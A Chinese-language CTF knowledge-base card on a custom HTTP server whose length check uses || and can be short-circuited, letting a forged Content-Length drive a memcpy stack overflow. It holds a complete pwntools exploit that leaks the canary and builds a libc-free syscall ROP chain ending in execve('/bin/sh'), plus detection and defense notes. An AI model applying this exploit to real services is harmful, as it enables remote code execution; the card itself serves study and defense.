---
id: binary-pwn-stack-http-content-length-or-guard-bypass-overflow
title: 自研 HTTP 服务伪造 Content-Length：|| 短路绕过长度校验，memcpy 栈溢出打 syscall ROP
type: scenario
domain: binary
path: binary/pwn/stack
technique: http-content-length-or-guard-bypass-stack-overflow
tags:
- pwn
- stack-overflow
- http
- content-length
- logic-bug
- memcpy
- canary
- rop
- syscall
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1094
  verified_at: '2026-12-12T22:22:48+08:00'
  notes: 已对照原文全文与28张图片核对：Host/Content-Length/Content字符串提取、v10[1]=strlen(host)<=0x2f与lengthtag/v12的||短路、memcpy(v14,content,v10[0])、v14[264]@rbp-0x110、0x109覆盖canary低位、无libc syscall链与长pop兼容/add路径均与图文一致；未复现
url: /docs/binary/pwn/stack/binary-pwn-stack-http-content-length-or-guard-bypass-overflow/
draft: false
kb_aliases:
- Content-Length 伪造栈溢出
- OR 短路绕过长度检查
- HTTP 服务 memcpy 长度可控
- 无 libc syscall execve
- 自研 HTTP 解析溢出
---

## 一句话结论

自研 HTTP 服务把请求头 `Content-Length` 用 `sscanf("%d")` 转成整数后直接作为 `memcpy` 长度，而“长度合规”检查写成 `host短 || 声明长度≤0xF0 || 实际content长度≤0xF0` 的逻辑或——只要 Host 足够短就短路放行；伪造一个大 `Content-Length` 即可把 content 复制越过 264 字节栈缓冲区，配合 `show` 接口泄露 canary 后，用无 libc 的 syscall ROP（read 写 `/bin/sh` 到 bss + execve）拿 shell。

## 原理

- **自研解析器信任头部**：`getmessagefromheader` 在原始请求中字符串匹配 `Host`、`Content-Length`、`Content`，把对应值的指针保存到全局变量；`Content-Length` 的值由 `sscanf(contentlength, "%d", v10)` 解析。
- **校验逻辑写成逻辑或**：`sub_401F71` 中分别得到三个布尔量——host 长度是否 ≤0x2F（`v10[1]`）、声明长度是否 ≤0xF0（`lengthtag`）、`strlen(content)` 是否 ≤0xF0（`v12`），随后 `if (v10[1] || lengthtag || v12)` 才进入处理。语义应为“三者都合规”，用 `||` 后任一为真即放行：`Host: www.baidu.com`（13 字节）就让 host 标志为真，声明长度与实际 content 长度都不再受限。
- **拷贝长度取声明值**：进入分支后 `memcpy(v14, content, v10[0])`，`v14` 是 `rbp-0x110` 处 264 字节缓冲区，`v10[0]` 来自攻击者可控的 Content-Length；源 content 位于 4096 字节接收缓冲区内，可以发送远超 264 字节的数据。
- **栈布局与 canary**：`v14[264]` 之后紧邻 `rbp-8` 处的栈 canary。先发 `Content-Length: 0x109`、content 为 `'a'*0x109`：多出的 1 字节把 canary 最低位的 `\x00` 覆盖为 `'a'`；`show` 分支会把 `v14` 当字符串返回，字符串越过被覆盖的终止符继续输出 canary 其余字节，从而泄露 canary（该手法见关联卡）。
- **无 libc 的 syscall ROP**：样本剥离符号且没有提供 libc（函数全部重写），无法 ret2libc；exp 用 `pop rdi`、`pop rsi`、`pop rax,rdx,rbx`、`syscall`、`ret` 等 gadget 拼链：先 `read(0, bss, 0x200)` 把 `/bin/sh` 写入可写 bss，再 `execve(bss, 0, 0)`。
- **链首兼容路由检查**：溢出返回后程序仍会用栈上的路径指针做字符串匹配（如找 `/add`），因此 ROP 链开头用多寄存器 `pop r12,r13,r14,r15,rbp` gadget，并把 `'a'*0x15 + '/add\x00'` 填充在其后：路由读到 `/add`，长 pop 又把这段填充消耗掉，后续才是真正的 gadget 地址。

## 触发条件

- 自研/嵌入式 HTTP 服务自行解析请求头，`Content-Length` 与实际读取长度可能不一致。
- 长度/格式校验条件之间用逻辑或（或存在任一可短路条件），使攻击者只需满足其中一条。
- 进入分支后的 `memcpy`/`strcpy` 长度取自请求头而非实际数据长度，且目标为固定大小栈缓冲区。
- 存在可读回缓冲区的接口（如 show）用于泄露 canary；或 canary 可被其他方式绕过。
- 二进制非 PIE 或已知基址，有可用的 syscall/寄存器 gadget。

## 利用步骤

1. 按正常请求格式（`POST /<path> HTTP/1.1` + `Host` + `Content-Length` + `Content`）与服务器交互，确认 `show` 返回 content 缓冲区内容。
2. 第一段请求：短 Host + `Content-Length: 0x109` + `'a'*0x109`，让 memcpy 多写 1 字节覆盖 canary 最低位 `\x00`；从 `show` 响应中读回 canary（按关联卡方法重组 8 字节）。
3. 收集 gadget：`pop rdi`、`pop rsi`、`pop rax,rdx,rbx`、`syscall; ret`、多寄存器 pop gadget，以及可写 bss 地址。
4. 第二段请求：`POST /add` + `Content-Length: 768` + content = `'a'*0x108 + p64(canary) + p64(0) + <长pop gadget + 路径填充 + ROP 链>`。
5. ROP：`read(0, bss, 0x200)` 后发送 `/bin/sh\0`；再 `execve(bss, 0, 0)`；交互拿 shell。
6. 若返回后仍有路由字符串比较，确保链首长 pop 之后的填充中包含期望路径（如 `/add\0`），避免覆盖后的栈数据导致解析失败。

## PoC

```python
from pwn import *
context.arch = 'amd64'
p = process('./attachment')
elf = ELF('./attachment')

template = '''POST /{} HTTP/1.1\r
Host: www.baidu.com\r
User-Agent: Haha\r
Content-Length: {}\r
Content: {}\r
'''

# 1) 泄露 canary：覆盖最低位 \x00 后由 show 带出
p.send(template.format("show", 0x109, "a" * 0x109))
p.recvuntil(b'a' * 0x109)
canary = p.canary()          # 从后续字节重组 canary（见关联卡）

# 2) 无 libc syscall ROP
bss          = 0x4E8470      # 可写 bss
syscall_ret  = 0x458875      # syscall; ret
pop_rdi      = 0x40297f
pop_rsi      = 0x40a9ee
pop_rax_rdx_rbx = 0x4a4c4a
long_pop     = 0x40545d      # pop r12; pop r13; pop r14; pop r15; pop rbp; ret

rop  = p64(long_pop) + (b'a' * 0x15 + b'/add\x00').ljust(0x28, b'a')
rop += p64(pop_rdi) + p64(0)
rop += p64(pop_rsi) + p64(bss)
rop += p64(pop_rax_rdx_rbx) + p64(0) + p64(0x200) + p64(0)   # read(0, bss, 0x200)
rop += p64(syscall_ret)
rop += p64(pop_rdi) + p64(bss)
rop += p64(pop_rsi) + p64(0)
rop += p64(pop_rax_rdx_rbx) + p64(59) + p64(0) + p64(0)      # execve
rop += p64(syscall_ret)

payload = (b'POST /add HTTP/1.1\r\nHost: www.baidu.com\r\nUser-Agent: Haha\r\n'
           b'Content-Length: 768\r\nContent: ' + b'a' * 0x108 +
           p64(canary) + p64(0) + rop + b'\r\n')
p.send(payload)              # 注意结尾 \r\n，否则解析阶段可能失败
p.send(b'/bin/sh\x00')
p.interactive()
```

## 变体与关联

- 变体：校验条件写成 `||` 的任意组合（如“长度合法或内容非空”），只要存在一真即放行；同类 bug 也可写成 `&&` 但检查对象错误。
- 变体：拷贝来源可能是 `strlen(content)` 而目标长度取头部，或反之；核心是“校验的长度”和“使用的长度”不是同一个值。
- 变体：无 show 接口时可用其他信息泄露（响应回显、错误页）或爆破 canary（fork 服务适用）。
- 关联：[[binary-pwn-stack-canary-lowbyte-nul-overwrite-string-leak]]（本文使用的 canary 低位覆盖泄露）、[[binary-pwn-rop-magic-gadget-csu-bss-write-orw-no-libc-leak]]（无 libc 的 BSS 写 + ORW）、[[binary-pwn-rop-noret-jop-chain-bss-pivot-read-execve]]（BSS 写 `/bin/sh` + execve）、[[binary-pwn-stack-ld-linux-rop-mmap-leak-execve]]（无 libc 泄露的 ld-linux syscall ROP）、[[binary-pwn-stack-dir505-my-cgi-content-length-overflow-mipseb-rop]]（CGI Content-Length 溢出同族）。
- 边界：校验改用实际 `strlen`/读取返回值、拷贝长度取实际长度、三条条件用 `&&`、目标缓冲区足够大或开启 canary 且无泄露点时，链条受阻或需换利用方式。

## 检测与防御

- 检测：请求中 `Content-Length` 与实际 Content 长度不一致；Host 极短而 Content-Length 异常大；同一连接先 `show` 后 `add` 的探测模式；服务日志出现远超缓冲区的 content。
- 防御：以实际读取字节数（`recv/read` 返回值）为拷贝长度并做上限检查；长度校验用 `&&` 且三者都必须满足；`memcpy` 前校验 `len <= sizeof(dst) - 1`；开启栈保护并对 show 类回显做长度截断；不要把请求头声明值直接当内存操作长度。
